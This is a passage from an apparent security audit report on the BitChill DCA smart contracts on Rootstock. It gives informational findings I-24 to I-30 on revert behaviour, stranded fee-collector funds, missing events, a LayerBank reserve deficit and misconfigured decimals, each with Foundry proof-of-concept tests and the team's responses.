    (address[] memory t, uint256[] memory r) = _pairs(DOC, 0, DOC, 11);
    vm.prank(alice);
    dca.withdrawAllAccumulatedRbtc(t, r);
    assertEq(alice.balance - r0, c);
    vm.revertTo(s);

    (t, r) = _pairs(DOC, 0, DOC, 10);
    vm.prank(alice);
    vm.expectRevert();
    dca.withdrawAllAccumulatedRbtc(t, r);
    (t, r) = _pairs(DOC, 10, DOC, 0);
    vm.prank(alice);
    vm.expectRevert();
    dca.withdrawAllAccumulatedRbtc(t, r);
    assertEq(alice.balance, r0);
    vm.expectRevert();
    dca.getAccumulatedRbtcBalance(alice, DOC, 10);

    (t, r) = _one(DOC, 0);
    vm.prank(alice);
    dca.withdrawAllAccumulatedRbtc(t, r);
    assertEq(alice.balance - r0, c);
    uint256 d0 = _bal(DOC, alice);
    vm.prank(alice);
    dca.withdrawToken(DOC, badId, type(uint256).max);
    assertEq(_bal(DOC, alice) - d0, 1_000 ether);
}

// I-23: an EOA or inert venue is accepted and the pair never buys
function test_I03_venueAddressesNotChecked() public {
    address[3] memory hs = [
        address(new IdleDocHandlerMoc(address(dca), DOC, fc, makeAddr("notMoc"), _fee(250 ether), address(this))),
        address(
            new IdleDocHandlerMoc(
                address(dca), DOC, fc, address(new InertContract()), _fee(250 ether), address(this)
            )
        ),
        address(
            _dexIdle(
                DOC, _uniX(makeAddr("noWrbtc"), makeAddr("noRouter"), ORACLE, new address[](0), _f(3000)), 250 ether
            )
        )
    ];
    for (uint256 i; i < 3; ++i) {
        ops.registerRoute(20 + i, false);
        _assign(DOC, 20 + i, hs[i]);
        uint64 id = _create(alice, DOC, 1_000 ether, 100 ether, 20 + i);
        uint256 h0 = _bal(DOC, hs[i]);
        (bool ok, bytes memory err) = _buy(_b(DOC, 20 + i, _ids(id), 0, 0));
        assertFalse(ok);
        if (i == 0) assertEq(err.length, 0);
        if (i == 1) assertEq(bytes4(err), IPurchaseRbtc.PurchaseRbtc__InputAmountNotFullySpent.selector);
        assertEq(_bal(DOC, hs[i]), h0);
        assertEq(dca.getDcaSchedule(DOC, id).tokenBalance, 1_000 ether);
        uint256 u0 = _bal(DOC, alice);
        vm.prank(alice);
        dca.withdrawToken(DOC, id, type(uint256).max);
        assertEq(_bal(DOC, alice) - u0, 1_000 ether);
    }
}
```

## Team Response

Acknowledged.

Acknowledged under owner configuration trust. The existing runbook requires the released artifact, exact manager, token, owner, and constructor arguments to be verified before permanent assignment. Interface detection does not prove safe code. No broader on-chain admission change is planned.

The venue-address verification is clarified in the documentation in `f530de4f` and `7bffa4af` (PR #202).

# [I-24] `withdrawAll*` revert instead of skipping a bad pair

## Severity

Informational

## Location

`OperationsAdmin.sol#L160-L161`, `DcaManager.sol#L310-L325`, `DcaManager.sol#L353-L365`

## Description

Both multi-pair loops call `getHandler`, which reverts for a route index of 2^32 or more, though the comment says unassigned pairs are skipped. The interest loop has no per-pair isolation, so one paused LayerBank reserve reverts interest on every pair in the call. Nothing is lost; the caller retries pair by pair.

## Recommendation

Skip wide indexes; optionally `try`/`catch` each interest call and emit an event for a skipped pair.

```diff
+            if (routeIndexes[i] > type(uint32).max) continue;
```

## Proof of concept

`test_I05_overWidthRouteReverts`, `test_I05_pausedVenueAbortsInterest`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-24: a route index >= 2^32 reverts instead of being skipped
function test_I05_overWidthRouteReverts() public {
    di = _mocIdle();
    _assign(DOC, 0, address(di));
    _ok(_b(DOC, 0, _ids(_create(alice, DOC, 1_000 ether, 100 ether, 0)), 0, 0));
    uint256 c = di.getAccumulatedRbtcBalance(alice);
    uint256 wide = uint256(type(uint32).max) + 1;
    uint256 r0 = alice.balance;
    (address[] memory t, uint256[] memory r) = _pairs(DOC, 0, DOC, wide);
    bytes memory e = abi.encodeWithSelector(SafeCast.SafeCastOverflowedUintDowncast.selector, 32, wide);
    vm.startPrank(alice);
    vm.expectRevert(e);
    dca.withdrawAllAccumulatedRbtc(t, r);
    vm.expectRevert(e);
    dca.withdrawAllAccumulatedInterest(t, r);
    assertEq(alice.balance, r0);
    (t, r) = _pairs(DOC, 0, DOC, 999);
    dca.withdrawAllAccumulatedRbtc(t, r);
    vm.stopPrank();
    assertEq(alice.balance - r0, c);
}

// I-24: one paused reserve blocks interest on every pair
function test_I05_pausedVenueAbortsInterest() public {
    _assign(DOC, LB, address(_mocLb()));
    _assign(USDT0, LB, address(_dexLb(USDT0, AUSDT0, _uni0(), 250e6)));
    _create(alice, DOC, 1_000 ether, 100 ether, LB);
    _create(alice, USDT0, 1_000e6, 100e6, LB);
    vm.warp(block.timestamp + 30 days);
    (address[] memory t, uint256[] memory r) = _pairs(DOC, LB, USDT0, LB);
    uint256 s = vm.snapshot();
    _setCfg(USDT0, LBP.getConfiguration(USDT0) | (uint256(1) << 60));
    vm.prank(alice);
    vm.expectRevert(bytes("29"));
    dca.withdrawAllAccumulatedInterest(t, r);
    assertEq(_bal(DOC, alice), 0);
    uint256 q = dca.getAccruedInterest(alice, DOC, LB);
    (address[] memory t1, uint256[] memory r1) = _one(DOC, LB);
    vm.prank(alice);
    dca.withdrawAllAccumulatedInterest(t1, r1);
    assertGe(_bal(DOC, alice), q);
    vm.revertTo(s);
    vm.prank(alice);
    dca.withdrawAllAccumulatedInterest(t, r);
    assertGt(_bal(DOC, alice), 0);
    assertGt(_bal(USDT0, alice), 0);
}

function _mockDex() internal {
    usd = new MUsd();
    mw = new MWrbtc();
    mr = new MRouter(mw);
    vm.deal(address(mr), type(uint128).max);
    mh = _dexIdle(
        address(usd), _uniX(address(mw), address(mr), address(new MOracle()), new address[](0), _f(500)), 250e6
    );
    _assign(address(usd), 0, address(mh));
    dca.setTokenMinPurchaseAmount(address(usd), 25e6);
}

function _claimAs(address who) internal returns (uint256) {
    (address[] memory t, uint256[] memory r) = _one(address(usd), 0);
    uint256 b = who.balance;
    vm.prank(who);
    dca.withdrawAllAccumulatedRbtc(t, r);
    return who.balance - b;
}
```

## Team Response

Acknowledged.

The caller supplies route indexes that must fit `uint32`; an out-of-range index is invalid input. A failure on one assigned venue reverts the bulk call by design. The caller can claim healthy pairs separately. We retain atomic execution.

The `uint32` bound is clarified in the documentation in `f530de4f` and `7bffa4af` (PR #202).

# [I-25] A fee collector that cannot call `DcaManager` can never claim

## Severity

Informational

## Location

`PurchaseFees.sol#L78-L82`, `PurchaseRbtc.sol#L186-L213`, `DcaManager.sol#L353-L365`

## Description

Fees are credited to the collector in the handler's rBTC book, and only the collector itself can pay them out through `withdrawAllAccumulatedRbtc`. A receive-only contract, the handler or `DcaManager` as collector never can, so every fee (79.76e12 wei per 500-unit purchase in the test) stays on the handler. User funds are unaffected. This needs an owner mistake.

## Recommendation

Put the requirement in the runbook and refuse the handler itself:

```diff
-    if (feeCollector == address(0)) revert PurchaseFees__InvalidFeeCollector();
+    if (feeCollector == address(0) || feeCollector == address(this)) revert PurchaseFees__InvalidFeeCollector();
```

## Proof of concept

`test_I06_feeCollectorCannotClaim`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-25: a collector that cannot call DcaManager is never paid
function test_I06_feeCollectorCannotClaim() public {
    _mockDex();
    uint64 id = _create(alice, address(usd), 4_000e6, 500e6, 0);
    address capable = address(new PassiveCollector());
    mh.setFeeCollector(capable);
    _ok(_b(address(usd), 0, _ids(id), 0, 0));
    uint256 cc = mh.getAccumulatedRbtcBalance(capable);
    assertGt(cc, 0);
    assertEq(_claimAs(capable), cc);

    vm.warp(block.timestamp + 1 days);
    address passive = address(new PassiveCollector());
    mh.setFeeCollector(passive);
    _ok(_b(address(usd), 0, _ids(id), 0, 0));
    uint256 stranded = mh.getAccumulatedRbtcBalance(passive);
    assertEq(stranded, 79.76e12);
    assertEq(_claimAs(address(this)), 0);
    assertEq(_claimAs(swapper), 0);
    assertGt(_claimAs(alice), 0);
    assertEq(mh.getAccumulatedRbtcBalance(passive), stranded);
    assertEq(passive.balance, 0);
    assertGe(mw.balanceOf(address(mh)), stranded);

    address[2] memory selfs = [address(mh), address(dca)];
    for (uint256 i; i < 2; ++i) {
        vm.warp(block.timestamp + 1 days);
        mh.setFeeCollector(selfs[i]);
        _ok(_b(address(usd), 0, _ids(id), 0, 0));
        uint256 c = mh.getAccumulatedRbtcBalance(selfs[i]);
        assertGt(c, 0);
        vm.prank(selfs[i]);
        (bool ok,) = address(mh).call(abi.encodeWithSignature("withdrawAccumulatedRbtc(address)", selfs[i]));
        assertFalse(ok);
        assertEq(mh.getAccumulatedRbtcBalance(selfs[i]), c);
    }
}

function _last(Vm.Log[] memory logs, address e, bytes32 topic) internal pure returns (uint256 n, uint256 v) {
    for (uint256 i; i < logs.length; ++i) {
        if (logs[i].emitter == e && logs[i].topics[0] == topic) {
            ++n;
            v = abi.decode(logs[i].data, (uint256));
        }
    }
}

function _balEvents(address e) internal returns (uint256 n, uint256 v) {
    return _last(vm.getRecordedLogs(), e, IDcaManager.DcaManager__TokenBalanceUpdated.selector);
}
```

## Team Response

Acknowledged.

Acknowledged as an owner configuration requirement. The collector must be able to call `DcaManager` and receive native rBTC. Changing the collector does not move fees already credited to the previous address.

The requirement is stated in the documentation in `f530de4f` and `7bffa4af` (PR #202).

# [I-26] Create, delete and interest payouts miss events

## Severity

Informational

## Location

`DcaManager.sol#L158-L162`, `DcaManager.sol#L232-L247`, `LendingHandler.sol#L60-L64`, `TokenHandler.sol#L80-L85`

## Description

Create and delete change a balance but emit no `DcaManager__TokenBalanceUpdated`, unlike every other balance write. `withdrawInterest` pays with a direct `safeTransfer`, so it emits no `TokenHandler__TokenWithdrawn`, unlike principal payouts. Indexers that rebuild balances or outflows from these events get wrong numbers. State is correct.

## Recommendation

```diff
+        emit DcaManager__TokenBalanceUpdated(token, scheduleId, depositAmount); // create
+        emit DcaManager__TokenBalanceUpdated(token, scheduleId, 0); // delete
             i_stablecoin.safeTransfer(user, stablecoinReceived);
+            emit TokenHandler__TokenWithdrawn(address(i_stablecoin), user, stablecoinReceived);
```

## Proof of concept

`test_I07_balanceEventMissingOnCreateAndDelete`, `test_I07_interestPayoutEmitsNoTokenWithdrawn`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-26: create and delete emit no TokenBalanceUpdated
function test_I07_balanceEventMissingOnCreateAndDelete() public {
    _assign(DOC, LB, address(_mocLb()));
    vm.recordLogs();
    uint64 id = _create(alice, DOC, 1_000 ether, 100 ether, LB);
    (uint256 n, uint256 v) = _balEvents(address(dca));
    assertEq(n, 0);
    deal(DOC, alice, 100 ether);
    vm.recordLogs();
    vm.prank(alice);
    dca.depositToken(DOC, id, 100 ether);
    (n, v) = _balEvents(address(dca));
    assertEq(n, 1);
    assertEq(v, 1_100 ether);
    vm.recordLogs();
    _ok(_b(DOC, LB, _ids(id), 0, 0));
    (n,) = _balEvents(address(dca));
    assertEq(n, 1);
    vm.recordLogs();
    vm.prank(alice);
    dca.deleteDcaSchedule(DOC, id, 0);
    Vm.Log[] memory logs = vm.getRecordedLogs();
    (n,) = _last(logs, address(dca), IDcaManager.DcaManager__DcaScheduleDeleted.selector);
    assertEq(n, 1);
    (n,) = _last(logs, address(dca), IDcaManager.DcaManager__TokenBalanceUpdated.selector);
    assertEq(n, 0);
}

// I-26: interest payouts emit no TokenWithdrawn
function test_I07_interestPayoutEmitsNoTokenWithdrawn() public {
    address h = address(_mocLb());
    _assign(DOC, LB, h);
    uint64 id = _create(alice, DOC, 1_000 ether, 100 ether, LB);
    vm.warp(block.timestamp + 30 days);
    assertGt(dca.getAccruedInterest(alice, DOC, LB), 0);
    (address[] memory t, uint256[] memory r) = _one(DOC, LB);
    vm.startPrank(alice);
    vm.recordLogs();
    dca.withdrawAllAccumulatedInterest(t, r);
    Vm.Log[] memory logs = vm.getRecordedLogs();
    uint256 paid = _bal(DOC, alice);
    (uint256 n, uint256 v) = _last(logs, h, ILendingHandler.LendingHandler__InterestWithdrawn.selector);
    assertEq(n, 1);
    assertEq(v, paid);
    (n,) = _last(logs, h, ITokenHandler.TokenHandler__TokenWithdrawn.selector);
    assertEq(n, 0);

    vm.recordLogs();
    dca.withdrawToken(DOC, id, 100 ether);
    vm.stopPrank();
    (n, v) = _last(vm.getRecordedLogs(), h, ITokenHandler.TokenHandler__TokenWithdrawn.selector);
    assertEq(n, 1);
    assertEq(v, _bal(DOC, alice) - paid);
}

function _i09Pools() internal returns (address poolA) {
    usd = new MUsd();
    IUni factory = IUni(IUni(ROUTER).factory());
    (uint256 price,,) = ICoinPairPrice(ORACLE).getPriceInfo();
    poolA = factory.createPool(USDT0, address(usd), 3000);
    IUni(poolA).initialize(uint160(1 << 96));
    deal(USDT0, address(this), 2_000_000e6);
    deal(address(usd), address(this), 4_000_000e6);
    IUni(poolA).mint(address(this), -887220, 887220, uint128(1_000_000e6), "");
    address poolB = factory.createPool(address(usd), WRBTC, 3000);
    uint256 wSide = 1_000_000e6 * 1e30 / price;
    IUni(poolB)
        .initialize(
            IUni(poolB).token0() == address(usd)
                ? uint160(Math.sqrt(Math.mulDiv(1e30, 1 << 192, price)))
                : uint160(Math.sqrt(Math.mulDiv(price, 1 << 192, 1e30)))
        );
    vm.deal(address(this), 3 * wSide);
    IWRBTC(WRBTC).deposit{value: 3 * wSide}();
    IUni(poolB).mint(address(this), -887220, 887220, uint128(Math.sqrt(1_000_000e6 * wSide)), "");
}

function uniswapV3MintCallback(uint256 a0, uint256 a1, bytes calldata) external {
    if (a0 > 0) IERC20(IUni(msg.sender).token0()).transfer(msg.sender, a0);
    if (a1 > 0) IERC20(IUni(msg.sender).token1()).transfer(msg.sender, a1);
}

function _i09Owed(Claimant cl) internal view returns (uint256) {
    return dx.getAccumulatedRbtcBalance(alice) + dx.getAccumulatedRbtcBalance(bob)
        + dx.getAccumulatedRbtcBalance(fc) + dx.getAccumulatedRbtcBalance(address(cl));
}
```

## Team Response

Acknowledged.

We retain the lifecycle event model. Creation supplies the opening balance through `DcaScheduleCreated`; deletion retires the schedule through `DcaScheduleDeleted`. `TokenBalanceUpdated` records intervening balance changes. Lending interest payouts emit `InterestWithdrawn`. Consumers must read these events together.

The descriptions that called one event a complete record of every lifecycle or payout action are corrected in `f530de4f` and `7bffa4af` (PR #202): `TokenBalanceUpdated` and `TokenWithdrawn` now say what they cover.

# [I-27] LayerBank's index hides the USDT0 reserve deficit

## Severity

Informational

## Location

`LayerBankHandler.sol#L67-L69`

## Description

Shares are valued with `getReserveNormalizedIncome`, which ignores the reserve deficit. At block 9418778 USDT0 claims exceed cash plus debt by 679.44 (about 0.15%), yet BitChill reports full value. Withdrawals pay in full today; if LayerBank ever cuts them, the last redeemers bear it, as in L-03. The test proves the live premise only.

## Recommendation

Monitor `getReserveDeficit` and correct `AUDIT_GUIDE.md:217-219`.

## Proof of concept

`test_I11_reserveDeficitNotInIndex`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-27: a 679.44 USDT0 deficit, yet withdrawals pay in full
function test_I11_reserveDeficitNotInIndex() public {
    uint256 backing = LBP.getVirtualUnderlyingBalance(USDT0) + IERC20(USDT0_DEBT).totalSupply();
    uint256 claims = IERC20(AUSDT0).totalSupply();
    assertEq(LBP.getReserveDeficit(USDT0), 679_442_192);
    assertGt(claims, backing);
    assertLt((claims - backing) * 10_000 / claims, 20);
    _lbSupply(alice, USDT0, 10_000e6);
    vm.prank(alice);
    LBP.withdraw(USDT0, 9_999e6, alice);
    assertEq(_bal(USDT0, alice), 9_999e6);
}
```

## Team Response

Acknowledged.

Acknowledged as an external solvency assumption. The normalized income index is the venue's accounting rate, not proof that every claim has economic backing. The reported deficit does not itself establish a current payout haircut. No BitChill-side haircut calculation is planned.

The valuation assumption is clarified in the documentation in `f530de4f` and `7bffa4af` (PR #202).

# [I-28] Fee bound and minimum purchase have no decimals check

## Severity

Informational

## Location

`PurchaseFees.sol#L56-L75`, `DcaManager.sol#L418-L422`

## Description

Both setters take raw base units. A USDT0 fee bound of `250e18` instead of `250e6` charges the maximum fee: 100.00 instead of 23.95 on 10,000, a 75.82 loss per purchase. A `25 ether` USDT0 minimum blocks every new schedule and amount edit. This needs an owner input error.

## Recommendation

Add a whole-token sanity ceiling to both setters, or list the 6-decimal constants in the runbook.

## Proof of concept

`test_I12_wrongDecimalsFeeBound`, `test_I12_wrongDecimalsMinPurchase`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-28: an 18-decimal fee bound costs about 75.82 per purchase
function test_I12_wrongDecimalsFeeBound() public {
    _mockDex();
    uint64 id = _create(alice, address(usd), 100_000e6, 10_000e6, 0);
    uint256[3] memory buyer;
    uint256[3] memory fee;
    uint112[3] memory bound = [uint112(250e6), 250e18, 250e6];
    for (uint256 i; i < 3; ++i) {
        vm.warp(block.timestamp + 1 days);
        mh.setFeeRateParams(20, 100, bound[i]);
        assertEq(mh.getFeeSettings().feePurchaseLowerBound, bound[i]);
        uint256 u0 = mh.getAccumulatedRbtcBalance(alice);
        uint256 f0 = mh.getAccumulatedRbtcBalance(fc);
        _ok(_b(address(usd), 0, _ids(id), 0, 0));
        buyer[i] = mh.getAccumulatedRbtcBalance(alice) - u0;
        fee[i] = mh.getAccumulatedRbtcBalance(fc) - f0;
    }
    assertApproxEqAbs(buyer[0] + fee[0], buyer[1] + fee[1], 2);
    assertGt(fee[1], fee[0]);
    assertApproxEqAbs(buyer[2], buyer[0], 2);
    assertApproxEqAbs((buyer[0] - buyer[1]) * mr.price() / 1e30, (100e6 - 23.95e6) * 997 / 1000, 5_000);
}

// I-28: an 18-decimal minimum blocks creates and edits
function test_I12_wrongDecimalsMinPurchase() public {
    _assign(USDT0, 0, address(_dexIdle(USDT0, _uni0(), 250e6)));
    uint64 id = _create(alice, USDT0, 1_000e6, 100e6, 0);
    dca.setTokenMinPurchaseAmount(USDT0, 25 ether);
    bytes memory e = abi.encodeWithSelector(
        IDcaManager.DcaManager__PurchaseAmountMustBeAtLeastMinimum.selector, USDT0, 25 ether
    );
    vm.expectRevert(e);
    this.createAs(bob);
    vm.prank(alice);
    vm.expectRevert(e);
    dca.updatePurchaseAmount(USDT0, id, 150e6);
    dca.setTokenMinPurchaseAmount(USDT0, 25e6);
    this.createAs(bob);
}

function createAs(address u) external returns (uint64) {
    return _create(u, USDT0, 1_000e6, 100e6, 0);
}
```

## Team Response

Acknowledged.

Acknowledged as an owner input requirement. Fee thresholds and purchase minimums use the token's base units. We will not introduce a universal whole-token ceiling.

The per-token units are made explicit in the documentation in `f530de4f` and `7bffa4af` (PR #202).

# [I-29] `withdrawTokenAndInterest` pays out principal before reverting on an idle route

## Severity

Informational

## Location

`DcaManager.sol#L265-L274`

## Summary

On an idle (non-lending) route, `withdrawTokenAndInterest` does the principal payout work and only then reverts with `TokenIsNotLent`. The two other lending-only entry points check the route class first.

## Description

`withdrawTokenAndInterest` (`DcaManager.sol:265-274`) calls `_withdrawToken` (:271), which debits the balance (:755), emits `TokenBalanceUpdated` (:756) and calls the handler (:760). `_checkTokenIsLent` (:272, :797-799) then reverts. The revert undoes everything. `topUpFromInterest` (:285) and `withdrawLendingShares` (:338) check first. The order looks like a happy-path saving (`_withdrawToken` returns the route index and handler so they need not be re-resolved).

## Impact

Gas only, for the owner on a mistaken call: 35,342 gas against 7,990 for the fail-first sibling, about 27.4k more (Foundry's Ethereum schedule). No state or funds survive the revert, and a stranger cannot reach the payout.

## Recommendation

Read the route index and call `_checkTokenIsLent` before `_withdrawToken`, or note the trade-off in the NatSpec.

## Team Response

Acknowledged.

Acknowledged as a gas trade-off for an invalid call. The final revert undoes the payout and all state changes. We retain the shared principal path. `withdrawTokenAndInterest` already states that an idle schedule reverts.

# [I-30] The protected purchase window refuses an unpause, which cannot invalidate a batch

## Severity

Informational

## Location

`DcaManager.sol#L81`, `DcaManager.sol#L211-L216`

## Description

`whenUserMutationsAllowed` says it refuses "only the user actions that can invalidate a batch". `setSchedulePaused` applies it to both pausing and unpausing. A paused schedule is never a row in a valid batch, so unpausing cannot break one. Even so, users cannot resume a paused schedule during a window. That is up to 5 blocks, or with no limit while a swapper keeps reopening the window (L-06).

## Proof of concept

Add to `test/unit/ProtectedPurchaseWindowTest.t.sol`:

```solidity
function testUnpauseIsLockedDuringWindow() external {
    uint64 id = _scheduleId();
    vm.prank(USER);
    dcaManager.setSchedulePaused(address(stablecoin), id, true);
    _activateWindow();
    vm.expectRevert(); // DcaManager__UserMutationsLocked
    vm.prank(USER);
    dcaManager.setSchedulePaused(address(stablecoin), id, false);
}
```

## Recommendation

Check the window only when pausing: drop the modifier and add `if (paused) _requireUserMutationsAllowed();`. If unpausing is meant to be locked, update the modifier comment to say so.

## Team Response

Acknowledged.

The observation is correct. Unpausing an excluded schedule does not invalidate an already prepared batch, yet the current guard blocks both pause directions.

We will keep the current behavior. `setSchedulePaused` handles both directions in one function, and a direction-specific window check would make it harder to read for little benefit. A window lasts five blocks, and the prepared bot does not open windows. A user can unpause once the window ends. Repeated activations are addressed separately in L-06.

Documented in `f530de4f` (PR #202). The behavior is unchanged. `IDcaManager.setSchedulePaused`, invariant 10 and `PROPERTIES.md` GL-18 now say both directions revert with `UserMutationsLocked` during a window.
